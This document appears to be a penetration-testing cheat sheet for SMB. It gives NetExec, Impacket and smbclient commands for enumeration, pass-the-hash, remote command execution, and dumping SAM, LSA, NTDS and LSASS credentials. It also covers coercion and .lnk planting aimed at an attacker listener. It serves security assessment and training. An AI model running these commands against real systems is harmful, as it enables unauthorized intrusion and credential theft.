# SMB

Back to [Services](README.md) | Related: [LDAP](ldap.md) | [NFS](nfs.md) | [MSSQL](mssql.md) | [WinRM](winrm.md)

Reference: [SMB Enumeration Cheatsheet - 0xdf](https://0xdf.gitlab.io/cheatsheets/smb-enum)

SMB normally listens on TCP 445. The primary goal is usually the file system: find readable data, writable locations, and clues for the next step. User enumeration and missing patches are secondary checks.

## Checklist

When TCP 445 is open:

1. Enumerate the host and note the hostname, domain, OS build, SMB signing state, and SMBv1 state.
2. List shares with valid credentials, guest, and null authentication.
3. Browse each readable share and look for files, scripts, backups, and configuration data.
4. Spider shares at scale and search file names and contents.
5. Enumerate users and groups through RID cycling or SAMR.
6. Check for SMB vulnerabilities on older or unpatched systems.

## Tools

| Tool | Use |
|---|---|
| `nxc` / `netexec` | Host, share, user, session, module, and credential operations |
| `smbclient` | Interactive share browsing and file transfer |
| `manspider` | Search large shares by filename, extension, and content |
| Impacket | `smbclient.py`, `lookupsid.py`, and `samrdump.py` |
| `nmap` | Service detection and SMB vulnerability scripts |
| `smbmap`, `enum4linux-ng` | Alternative share and host enumeration |

Tool setup:

```bash
pipx install git+https://github.com/Pennyw0rth/NetExec
sudo apt install smbclient nmap
pipx install impacket
docker run --rm -it blacklanternsecurity/manspider
```

## NetExec Authentication

Null session:

```bash
nxc smb <TARGET_IP> -u '' -p ''
```

Guest account:

```bash
nxc smb <TARGET_IP> -u 'guest' -p ''
nxc smb <TARGET_IP> -u 'guest' -p '<INVALID_PASSWORD>'
```

Password authentication:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>'
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --local-auth
```

Pass-the-Hash:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -H '<NT_HASH>'
nxc smb <TARGET_IP> -u '<USERNAME>' -H '<LM_HASH>:<NT_HASH>'
```

Kerberos:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -k
```

Credential files:

```bash
nxc smb <TARGET_IP> -u <USERS_FILE> -p <PASSWORDS_FILE>
nxc smb <TARGET_IP> -u <USERS_FILE> -H <HASHES_FILE>
```

Try more than one authentication path before concluding that SMB is inaccessible:

* No credentials
* Guest or a bad username with a blank password
* Valid domain or local credentials
* Kerberos where NTLM authentication is disabled

## Host and Share Enumeration

```bash
nxc smb <TARGET_IP>
nxc smb <TARGET_IP> --shares
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --shares
nxc smb <TARGET_IP> -u 'guest' -p '' --shares
nxc smb <TARGET_IP> -u 'guest' -p '<INVALID_PASSWORD>' --shares
nxc smb <TARGET_IP> --shares -u '<INVALID_USER>' -p '<INVALID_PASSWORD>'
smbclient -N -L //<TARGET_IP>
smbclient -L //<TARGET_IP> -U '<USERNAME>'
echo exit | smbclient -L //<TARGET_IP>
```

Alternative share enumeration:

```bash
smbmap -H <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>'
enum4linux-ng -A <TARGET_IP>
```

The basic `nxc smb` banner usually shows the hostname, domain, Windows build, whether signing is required, and whether SMBv1 is enabled.

### Users, Groups, and Sessions

```bash
# Users
nxc smb <TARGET_IP> -u '' -p '' --users
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --users

# Groups
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --groups
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --local-groups

# Sessions and logged-on users
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --sessions
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --loggedon-users

# Password policy
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --pass-pol
```

Comprehensive enumeration:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' \
  --shares --users --groups --local-groups \
  --loggedon-users --sessions --rid-brute --pass-pol
```

SMB signing detection:

```bash
nxc smb <TARGET_IP> --gen-relay-list <RELAY_TARGETS_FILE>
nxc smb <TARGET_CIDR> --gen-relay-list <RELAY_TARGETS_FILE>
```

## Browse Shares

```bash
smbclient //<TARGET_IP>/<SHARE> -N
smbclient //<TARGET_IP>/<SHARE> -U '<USERNAME>' '<PASSWORD>'
```

Inside `smbclient`:

```text
cd <DIR>
ls
get <FILE>
recurse on
mget *
```

## NetExec File Operations

Download a file:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' \
  --get-file '<REMOTE_PATH>' '<LOCAL_PATH>' --share '<SHARE>'
```

Upload a file:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' \
  --put-file '<LOCAL_PATH>' '<REMOTE_PATH>' --share '<SHARE>'
```

## Spider Shares

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M spider_plus
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M spider_plus \
  -o DOWNLOAD_FLAG=True

manspider.py --threads 256 <TARGET_CIDR> -u '<USERNAME>' -p '<PASSWORD>'
```

`spider_plus` records share-file metadata, including paths, timestamps, and sizes. `manspider` searches large shares for filenames and content, including PDFs and Office documents.

Inspect the collected metadata:

```bash
cat /tmp/nxc_spider_plus/<TARGET_IP>.json
```

Filter spider results:

```bash
# Exclude administrative shares
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M spider_plus \
  -o EXCLUDE_DIR=IPC$,ADMIN$

# Search for specific extensions
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M spider_plus \
  -o EXTENSIONS=xlsx,docx,pdf
```

## Kerberos Authentication

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -k
smbclient.py '<DOMAIN>/<USERNAME>:<PASSWORD>@<TARGET_HOST>' -k -no-pass
```

Inside the Impacket client, use `shares`, `use <SHARE>`, and `ls`.

## User and Object Enumeration

RID cycling:

```bash
lookupsid.py 'guest@<TARGET_IP>' -no-pass
nxc smb <TARGET_IP> -u 'guest' -p '' --rid-brute
```

SAM remote interface:

```bash
samrdump.py '<DOMAIN>/<USERNAME>:<PASSWORD>@<TARGET_IP>'
```

Manual RPC lookup:

```bash
rpcclient <TARGET_IP> -U 'guest%'
```

At the `rpcclient` prompt:

```text
lookupnames <USERNAME>
lookupsids <SID>
```

## Command Execution

Execute a command:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -x 'whoami'
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -x 'ipconfig /all'
```

Execute PowerShell:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -X 'Get-Process'
```

## Credential Harvesting

### Local Credential Extraction

SAM database:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --sam
```

LSA secrets:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --lsa
```

DPAPI credentials:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --dpapi
```

Combined extraction:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --sam --lsa --dpapi
```

### Domain Credential Extraction

NTDS.dit extraction:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --ntds
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --ntds --user '<USERNAME>'
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M ntdsutil
```

LSASS process memory:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M lsassy
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M nanodump
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M handlekatz
```

### LAPS

Read LAPS passwords with an account that has the required AD permissions:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --laps
nxc ldap <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M laps
nxc ldap <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --laps
```

See [LDAP](ldap.md#netexec-ldap) for more directory-side LAPS checks.

### GPP Passwords and AutoLogin

Microsoft patched the GPP credential issue in 2014, but upgraded environments may still contain legacy XML in SYSVOL.

```bash
# Encrypted passwords in GPP XML files
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M gpp_password

# AutoLogon credentials stored through GPP
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M gpp_autologin
```

Both modules only need standard domain user credentials and are worth running on every internal assessment.

### Cloud Credentials

Microsoft Online Services account:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M msol
```

## Vulnerability Scanning

### Common Active Directory Vulnerabilities

ZeroLogon, CVE-2020-1472:

```bash
nxc smb <DC_IP> -u '' -p '' -M zerologon
nxc smb <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' -M zerologon
```

The module checks the vulnerable condition without completing the attack. Run the unauthenticated check early.

PetitPotam:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M petitpotam
```

noPac, CVE-2021-42278 and CVE-2021-42287:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M nopac
```

PrintNightmare, CVE-2021-1675:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M printnightmare
```

### Coercion Checks

Test multiple coercion techniques:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M coerce_plus

nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M coerce_plus \
  -o LISTENER=<ATTACKER_IP>
```

A host that coerces authentication is a relay candidate. Pair it with the appropriate listener and relay tooling only within the authorized scope.

Individual checks:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M petitpotam
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M dfscoerce
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M printerbug
```

## Advanced Modules

### WebDAV Detection

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M webdav
nxc smb <TARGET_CIDR> -u '<USERNAME>' -p '<PASSWORD>' -M webdav
```

### Endpoint Protection Enumeration

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M enum_av
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M enum_av \
  -o SHOWALL=true
```

### Veeam Credential Extraction

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M veeam
```

### UNC Path Injection

Create shortcuts:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M slinky \
  -o SERVER=<ATTACKER_IP> NAME=document.lnk
```

Clean up shortcuts:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M slinky \
  -o CLEANUP=True
```

### SMB Share Analysis

Enumerate interesting files:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M spider_plus \
  -o DOWNLOAD_FLAG=True
```

Search for specific extensions:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M spider_plus \
  -o EXTENSIONS=xlsx,docx,pdf
```

## Registry and WMI

Read a registry key:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M reg \
  -o KEY=<REGISTRY_PATH>
```

Write a registry value:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M reg \
  -o KEY=<REGISTRY_PATH> VALUE=<DATA> TYPE=<TYPE>
```

Execute a WMI command:

```bash
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M wmi_exec \
  -o COMMAND='whoami'
```

## Nmap Vulnerability Checks

```bash
nmap --script smb-vuln* -p 139,445 <TARGET_IP>
```

SMB vulnerabilities are less common than misconfigurations, but older systems are worth checking for MS06-025, MS08-067, and MS17-010.

## Samba

`smbclient` also works against Samba shares on Linux hosts. Use service detection to identify the Samba version and check for known issues:

```bash
nmap -sCV -p 139,445 <TARGET_IP>
```

If the version is not clear from the scan, capture a null-session negotiation with `tcpdump` while running `smbclient -L <TARGET_IP>`, then inspect the SMB packet capture.
